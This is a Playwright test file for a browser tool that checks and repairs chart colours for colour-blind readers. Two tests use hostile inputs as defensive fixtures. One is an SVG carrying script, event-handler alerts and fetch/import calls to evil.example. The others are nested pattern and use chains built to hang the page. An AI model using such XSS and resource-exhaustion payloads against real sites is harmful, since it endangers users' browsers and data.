import { readFileSync } from 'node:fs';
import AxeBuilder from '@axe-core/playwright';
import { expect, test, type Page } from '@playwright/test';
import { NAMED_COLOURS } from '../../src/core/names.ts';
import { parseColour, toHex } from '../../src/core/color.ts';

const fixture = (name: string): string => `tests/fixtures/${name}`;
const ready = async (page: Page): Promise<void> => {
  await expect(page.locator('#views button')).toHaveCount(5);
  await expect(page.locator('#busy')).toHaveText('');
};
const start = async (page: Page): Promise<void> => {
  await page.goto('/');
  await ready(page);
};
const confirm = async (page: Page, n: number): Promise<void> => {
  await page.getByLabel('Data colours').fill(String(n));
  await page.getByRole('button', { name: 'Confirm' }).click();
};
const upload = async (page: Page, file: string | { name: string; text: string }): Promise<void> => {
  await page
    .locator('#file')
    .setInputFiles(
      typeof file === 'string'
        ? fixture(file)
        : { name: file.name, mimeType: 'image/svg+xml', buffer: Buffer.from(file.text) },
    );
};
const saved = async (page: Page, button: string): Promise<{ name: string; body: Buffer }> => {
  const [d] = await Promise.all([page.waitForEvent('download'), page.locator(button).click()]);
  return { name: d.suggestedFilename(), body: readFileSync(await d.path()) };
};

test('repairs the sample and saves an SVG that passes when reopened', async ({ page }) => {
  await start(page);
  await expect(page.locator('#verdict')).toContainText('Fails. 3 pairs of 6 too close');
  await expect(page.locator('#save-chart')).toBeHidden();
  await page.getByRole('button', { name: 'Repair colours' }).click();
  await expect(page.locator('#outcome')).toContainText('meet the required limits');
  await expect(page.locator('#verdict')).toContainText('Not certain.');
  await expect(page.locator('#doubts')).toContainText('has not been confirmed. 4 were tested');
  await confirm(page, 5);
  await expect(page.locator('#doubts')).toContainText('said to have 5 data colours, but 4');
  await confirm(page, 4);
  await expect(page.locator('#doubts li')).toHaveCount(0);
  await expect(page.locator('#verdict')).toContainText('Passes.');
  await expect(page.getByRole('radio', { name: 'Repaired' })).toBeChecked();
  await expect(page.locator('#stage')).toHaveAttribute('aria-label', /repaired, Normal view/);
  const { name, body } = await saved(page, '#save-chart');
  expect(name).toBe('synthetic-lines-repaired.svg');
  expect(body.toString()).not.toContain('#2ca02c');
  await upload(page, { name, text: body.toString() });
  await expect(page.locator('#file-name')).toHaveText(name);
  // A confirmation belongs to one file.
  await expect(page.locator('#verdict')).toContainText('Not certain.');
  await confirm(page, 4);
  await expect(page.locator('#verdict')).toContainText('Passes.');
});

test('repairs an uploaded PNG and the saved PNG passes when reopened', async ({ page }) => {
  await start(page);
  await upload(page, 'mpl-bars.png');
  await expect(page.locator('#file-name')).toHaveText('mpl-bars.png');
  await expect(page.locator('#inks tr')).toHaveCount(7);
  await page.locator('#repair').click();
  await expect(page.locator('#outcome')).toContainText('meet the required limits');
  const { name, body } = await saved(page, '#save-chart');
  await page.locator('#file').setInputFiles({ name, mimeType: 'image/png', buffer: body });
  await expect(page.locator('#file-name')).toHaveText('mpl-bars-repaired.png');
  await expect(page.locator('#inks tr')).toHaveCount(7);
  await confirm(page, 6);
  await expect(page.locator('#verdict')).toContainText('Passes.');
});

test('reads a JPEG and explains its limits', async ({ page }) => {
  await start(page);
  await upload(page, 'mpl-bars.jpg');
  await expect(page.locator('#inks tr')).toHaveCount(6);
  await expect(page.locator('#doubts')).toContainText('JPEG compression');
});

test('colours can be corrected by hand', async ({ page }) => {
  await start(page);
  const matrix = page.locator('#matrix tbody tr');
  await expect(matrix).toHaveCount(3);
  await page.getByLabel('Test #1f77b4').uncheck();
  await expect(matrix).toHaveCount(2);
  await expect(page.getByLabel('Test #1f77b4')).toBeFocused();
  await page.getByLabel('Add colour').fill('rebeccapurple');
  await page.getByLabel('Add colour').press('Enter');
  await expect(page.getByLabel('Test #663399')).toBeChecked();
  await page.getByLabel('Add colour').fill('nonsense');
  await page.getByRole('button', { name: 'Add', exact: true }).click();
  await expect(page.getByRole('alert')).toContainText('"nonsense" is not an opaque colour');
  await page.locator('#background').fill('#000000');
  await page.getByRole('button', { name: 'Set' }).click();
  await expect(page.locator('#inks tr', { hasText: '#ff7f0e' })).toContainText('8.29:1');
});

test('a colour can be picked from the picture', async ({ page }) => {
  await start(page);
  await upload(page, 'mpl-bars.png');
  await expect(page.locator('#file-name')).toHaveText('mpl-bars.png');
  await page.getByLabel('Test #1f77b4').uncheck();
  await expect(page.locator('#matrix tbody tr')).toHaveCount(4);
  const box = (await page.locator('#stage').boundingBox())!;
  await page.mouse.click(box.x + (box.width * 145) / 700, box.y + (box.height * 300) / 420);
  await expect(page.getByLabel('Test #1f77b4')).toBeChecked();
});

test('a kept colour does not move, and impossible limits are reported', async ({ page }) => {
  await start(page);
  await page.getByLabel('Keep #2ca02c').check();
  await page.locator('#repair').click();
  await expect(page.locator('#changes')).toContainText('#2ca02c kept');
  for (const c of ['#1f77b4', '#ff7f0e', '#d62728']) await page.getByLabel(`Keep ${c}`).check();
  await page.locator('#repair').click();
  await expect(page.locator('#outcome')).toContainText('No palette was found');
});

test('limits and views change the verdict', async ({ page }) => {
  await start(page);
  await confirm(page, 4);
  await page.getByLabel('Severity').fill('0');
  await expect(page.locator('#verdict')).toContainText('Passes.');
  await page.locator('#require-contrast').check();
  await expect(page.locator('#verdict')).toContainText('Fails. 1 colour below 3:1');
  await page.getByRole('button', { name: /Greyscale/ }).click();
  await expect(page.locator('#matrix-key')).toContainText('difference in lightness');
  await expect(page.getByRole('button', { name: /Greyscale/ })).toBeFocused();
  await expect(page.locator('#stage')).toHaveAttribute('aria-label', /Greyscale view/);
  const grey = await page.locator('#stage').evaluate((c: HTMLCanvasElement) => {
    const { data } = c.getContext('2d')!.getImageData(0, 0, c.width, c.height);
    return data.every((v, i) => i % 4 === 3 || v === data[i - (i % 4)]);
  });
  expect(grey).toBe(true);
});

test('exports every format', async ({ page }) => {
  await start(page);
  for (const [format, text, file] of [
    ['css', '--chart-1: #1f77b4;', 'palette.css'],
    ['json', '"outcome": "fail"', 'palette.json'],
    ['matplotlib', 'palette = ["#1f77b4", "#ff7f0e"', 'palette.py'],
    ['ggplot', 'palette <- c("#1f77b4", "#ff7f0e"', 'palette.R'],
  ] as const) {
    await page.getByLabel('Format').selectOption(format);
    await expect(page.locator('#snippet')).toContainText(text);
    const { name, body } = await saved(page, '#save-export');
    expect(name).toBe(file);
    expect(body.toString()).toContain(text);
  }
  await page.context().grantPermissions(['clipboard-read', 'clipboard-write']);
  await page.locator('#copy').click();
  await expect(page.locator('#copied')).toHaveText('Copied.');
  expect(await page.evaluate(() => navigator.clipboard.readText())).toContain('palette <- c(');
});

test('a chart that may be read incompletely is not certain', async ({ page }) => {
  await start(page);
  await upload(page, 'style-tint-line.png');
  await expect(page.locator('#file-name')).toHaveText('style-tint-line.png');
  await expect(page.locator('#verdict')).toContainText('Not certain.');
  await upload(page, {
    name: 'one.svg',
    text: '<svg viewBox="0 0 9 9"><circle fill="#0072b2" r="1"/></svg>',
  });
  await expect(page.locator('#file-name')).toHaveText('one.svg');
  await expect(page.locator('#verdict')).toContainText('Not certain.');
  // The message is one readable line, not one word a line.
  const key = page.locator('#matrix-key');
  await expect(key).toContainText('Two or more colours are needed');
  expect((await key.boundingBox())!.height).toBeLessThan(50);
});

test('small files made to hang the page are refused', async ({ page }) => {
  await start(page);
  const chain = (ref: (i: number) => string): string =>
    Array.from({ length: 9 }, (_, i) => ref(i)).join('');
  const files = {
    'patterns.svg': `<svg viewBox="0 0 9 9"><defs>${chain((i) => `<pattern id="p${i + 1}" width="1" height="1">${`<rect width="9" height="9" fill="url(#p${i})"/>`.repeat(10)}</pattern>`)}</defs><rect width="9" height="9" fill="url(#p9)"/></svg>`,
    'uses.svg': `<svg viewBox="0 0 9 9"><g id="a0"><path d="M0 0"/></g>${chain((i) => `<g id="a${i + 1}">${`<use href="#a${i}"/>`.repeat(10)}</g>`)}</svg>`,
  };
  for (const [name, text] of Object.entries(files)) {
    await upload(page, { name, text });
    await expect(page.getByRole('alert')).toContainText(`${name}: The SVG reuses elements`);
  }
  await upload(page, {
    name: 'selectors.svg',
    text: `<svg viewBox="0 0 9 9"><style>x g g g g g g g rect{fill:red}</style>${'<g>'.repeat(190)}<rect width="1" height="1" fill="#0072b2"/>${'</g>'.repeat(190)}</svg>`,
  });
  await expect(page.locator('#file-name')).toHaveText('selectors.svg');
  await upload(page, {
    name: 'encoded.svg',
    text: `<svg viewBox="0 0 9 9"><g id="a0"><path d="M0 0"/></g>${chain((i) => `<g id="a${i + 1}">${`<use href="#%61%3${i}"/>`.repeat(10)}</g>`)}</svg>`,
  });
  await expect(page.locator('#file-name')).toHaveText('encoded.svg');
});

test('bad files are explained and leave the open chart alone', async ({ page }) => {
  await start(page);
  const alert = page.getByRole('alert');
  await upload(page, { name: 'notes.txt', text: 'hello' });
  await expect(alert).toContainText('not a PNG, JPEG or SVG');
  await upload(page, { name: 'broken.svg', text: '<svg><g></svg>' });
  await expect(alert).toContainText('not well-formed');
  await page.locator('#file').setInputFiles({
    name: 'cut.png',
    mimeType: 'image/png',
    buffer: readFileSync(fixture('mpl-bars.png')).subarray(0, 300),
  });
  await expect(alert).toContainText('cut.png');
  await expect(page.locator('#file-name')).toHaveText('synthetic-lines.svg');
  await upload(page, {
    name: 'plain.svg',
    text: '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 9 9"/>',
  });
  await expect(page.locator('#inks')).toContainText('No separate colours were found');
  await expect(page.locator('#verdict')).toContainText('Tick at least one colour');
});

test('nothing leaves the browser, even with a hostile SVG', async ({ page }) => {
  const outside: string[] = [];
  const problems: string[] = [];
  page.on('request', (r) => {
    if (!/^(?:http:\/\/localhost:4212\/|blob:http:\/\/localhost:4212\/|data:)/.test(r.url()))
      outside.push(r.url());
  });
  page.on('console', (m) => m.type() === 'error' && problems.push(m.text()));
  page.on('pageerror', (e) => problems.push(e.message));
  page.on('dialog', (d) => {
    problems.push('dialog');
    void d.dismiss();
  });
  await start(page);
  const posts: string[] = [];
  page.on('request', (r) => {
    if (!r.url().startsWith('blob:') && !r.url().startsWith('data:')) posts.push(r.url());
  });
  await upload(page, {
    name: 'hostile.svg',
    text: `<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" viewBox="0 0 100 60" onload="alert(1)">
      <script>alert(2); fetch('https://evil.example/s')</script>
      <style>@import url(https://evil.example/a.css); .a{fill:#1f77b4} .b{fill:url(https://evil.example/p#x)}</style>
      <image href="https://evil.example/i.png" width="9" height="9"/>
      <foreignObject width="50" height="50"><img xmlns="http://www.w3.org/1999/xhtml" src="https://evil.example/f.png" onerror="alert(3)"/></foreignObject>
      <rect class="a" width="20" height="50"/><rect fill="#ff7f0e" x="30" width="20" height="50" onclick="alert(4)"/>
    </svg>`,
  });
  await expect(page.locator('#file-name')).toHaveText('hostile.svg');
  await expect(page.locator('#notes')).toContainText('Removed from the SVG for safety');
  await expect(page.locator('#inks tr')).toHaveCount(2);
  await ready(page);
  await page.locator('#stage').click({ position: { x: 5, y: 5 } });
  await page.waitForTimeout(300);
  expect(outside).toEqual([]);
  expect(posts).toEqual([]);
  expect(problems).toEqual([]);
  // The policy itself refuses an upload, whatever the code does.
  const blocked = await page.evaluate(() =>
    fetch('/anything', { method: 'POST', body: 'x' }).then(
      () => 'sent',
      () => 'blocked',
    ),
  );
  expect(blocked).toBe('blocked');
});

test('reads colours the way the browser does', async ({ page }) => {
  await page.goto('/');
  const inputs = [
    ...NAMED_COLOURS.keys(),
    'hsl(210, 40%, 55%)',
    'hsl(-30 100% 50% / .5)',
    'rgb(10%, 20.5%, 99%)',
    '#abc',
    '#1f77b480',
    'rgba(1,2,3,1)',
  ];
  const actual = await page.evaluate((list) => {
    const c = document.createElement('canvas').getContext('2d')!;
    return list.map((s) => {
      c.fillStyle = '#010203';
      c.fillStyle = s;
      return c.fillStyle;
    });
  }, inputs);
  inputs.forEach((s, i) => {
    const mine = parseColour(s)!;
    const theirs = parseColour(actual[i]!)!;
    expect(toHex(mine.rgb), s).toBe(toHex(theirs.rgb));
    expect(mine.alpha, s).toBeCloseTo(theirs.alpha, 1);
  });
});

for (const width of [1360, 390])
  test(`has no accessibility violations at ${width} px`, async ({ page }) => {
    await page.setViewportSize({ width, height: 844 });
    await start(page);
    const scan = async (): Promise<void> => {
      const { violations } = await new AxeBuilder({ page }).analyze();
      expect(violations.map((v) => `${v.id}: ${v.nodes[0]!.html}`)).toEqual([]);
    };
    await scan();
    await page.locator('#repair').click();
    await expect(page.locator('#outcome')).toContainText('meet the');
    await scan();
    const overflow = await page.evaluate(
      () => document.documentElement.scrollWidth - document.documentElement.clientWidth,
    );
    expect(overflow).toBe(0);
  });

test('works from the keyboard', async ({ page }) => {
  await start(page);
  await page.keyboard.press('Tab');
  await expect(page.locator('#file')).toBeFocused();
  await page.locator('#repair').focus();
  await page.keyboard.press('Enter');
  await expect(page.locator('#outcome')).toContainText('meet the');
  await page.locator('#view-deutan').focus();
  await page.keyboard.press('Space');
  await expect(page.locator('#view-deutan')).toHaveAttribute('aria-pressed', 'true');
});
